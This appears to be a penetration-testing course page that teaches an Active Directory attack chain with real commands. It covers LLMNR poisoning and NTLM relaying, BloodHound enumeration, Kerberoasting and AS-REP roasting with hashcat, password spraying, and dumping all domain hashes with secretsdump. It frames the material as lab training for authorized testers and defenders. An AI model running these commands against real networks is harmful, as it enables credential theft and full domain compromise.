![banner](https://capsule-render.vercel.app/api?type=rect&color=0:00A4EF,100:005A9E&height=100&section=header&text=Active%20Directory&fontSize=34&fontColor=ffffff)

[← Back to Academy home](../README.md)

Most real-world corporate engagements end up here. AD attack paths are the single highest-leverage skill you can build after web and Linux/Windows fundamentals — and almost no free "30 day" course covers it. This one walks the full kill chain with real commands.

> ⚠️ Every tool and command below dumps credentials, moves laterally, or abuses authentication. Run them **only** inside your own lab (GOAD, below) or an explicitly authorized engagement. These are the same techniques real attackers use — which is exactly why defenders must understand them.

## 🧠 Why AD Is Different

A web app is one target. An AD domain is hundreds of machines, thousands of accounts, and a web of trust relationships where one misconfigured service account can cascade into full domain compromise. You're not finding "a bug" — you're finding a *path*: from a single foothold, through a chain of privilege relationships, to Domain Admin. That's why the mental model here is a **graph**, not a checklist (and why BloodHound exists).

## 🏰 First: Stand Up The Lab

**[GOAD — Game of Active Directory](https://orange-cyberdefense.github.io/GOAD/)** (free, Orange Cyberdefense): a full self-hosted vulnerable AD environment — multiple forests, multiple domains, real misconfigurations. Nothing below is worth reading until you have a lab to run it against. GOAD is the best free one in existence (needs ~115GB disk and a capable host; the Windows VMs use free 180-day evaluation licenses).

## 🔗 The Kill Chain, Stage By Stage

### 1. Initial foothold — poison and relay

```bash
# poison LLMNR/NBT-NS to capture a hash from a mistyped network request
responder -I eth0 -wd

# relay what you captured straight to a host that accepts it — no cracking needed
impacket-ntlmrelayx -tf targets.txt -smb2support
```

### 2. Enumerate — see the whole graph

```bash
# collect everything AD knows about itself, from a non-domain-joined box
bloodhound-python -u user -p 'Password1' -d corp.local -c all -ns 10.10.10.10
```

Load the output into the **[BloodHound](https://github.com/SpecterOps/BloodHound)** GUI and run the built-in query *"Shortest Path to Domain Admins"*. This is the moment the engagement stops being guesswork — the graph literally draws your route.

### 3. Hunt credentials — Kerberoasting & AS-REP roasting

```bash
# Kerberoasting: request service tickets, crack them offline for service-account passwords
impacket-GetUserSPNs corp.local/user:Password1 -request -dc-ip 10.10.10.10

# AS-REP roasting: target accounts with pre-auth disabled
impacket-GetNPUsers corp.local/ -usersfile users.txt -no-pass -dc-ip 10.10.10.10
```

```bash
# crack what you roasted
hashcat -m 13100 kerberoast.hash rockyou.txt   # Kerberoast (TGS)
hashcat -m 18200 asrep.hash rockyou.txt        # AS-REP
```

### 4. Move laterally & spray

```bash
# validate creds and spray across the domain at scale
netexec smb 10.10.10.0/24 -u user -p 'Password1'
# '(Pwn3d!)' in the output means local admin on that host
```

### 5. Dump the keys to the kingdom

```bash
# once you have DA-equivalent rights, extract every hash from the domain
impacket-secretsdump -just-dc corp.local/admin:Password1@10.10.10.10
```

## 🛠️ Core Tools

| Tool | Role in the chain |
| --- | --- |
| [Responder](https://github.com/lgandx/Responder) | Stage 1 — the entry point into most internal engagements |
| [Impacket](https://github.com/fortra/impacket) | Stages 1, 3, 5 — `ntlmrelayx`, `GetUserSPNs`, `GetNPUsers`, `secretsdump` |
| [BloodHound](https://github.com/SpecterOps/BloodHound) | Stage 2 — the attack-path graph (this Academy's sibling project, Vantage, is "BloodHound for the web") |
| [NetExec](https://github.com/Pennyw0rth/NetExec) | Stage 4 — enumeration, spraying, lateral movement |
| Mimikatz | Credential extraction from memory — lab/authorized only |

## 📚 Free Methodology References

| Resource | Why it matters |
| --- | --- |
| [ired.team](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse) | Deep, practitioner-written AD & Kerberos abuse notes |
| [The Hacker Recipes](https://www.thehacker.recipes/) | Concise, current attack-technique reference |
| [HackTricks — AD Methodology](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology) | Exhaustive, free |
| [HTB's AD Pentesting Cheatsheet](https://www.hackthebox.com/blog/active-directory-penetration-testing-cheatsheet-and-guide) | A solid end-to-end walkthrough of the kill chain |
| [adsecurity.org](https://adsecurity.org/) | Older, but one of the deepest free AD-security archives around — most modern techniques trace back to a post here |

---
[← Back to Academy home](../README.md) · [Next: Mobile track →](mobile.md)
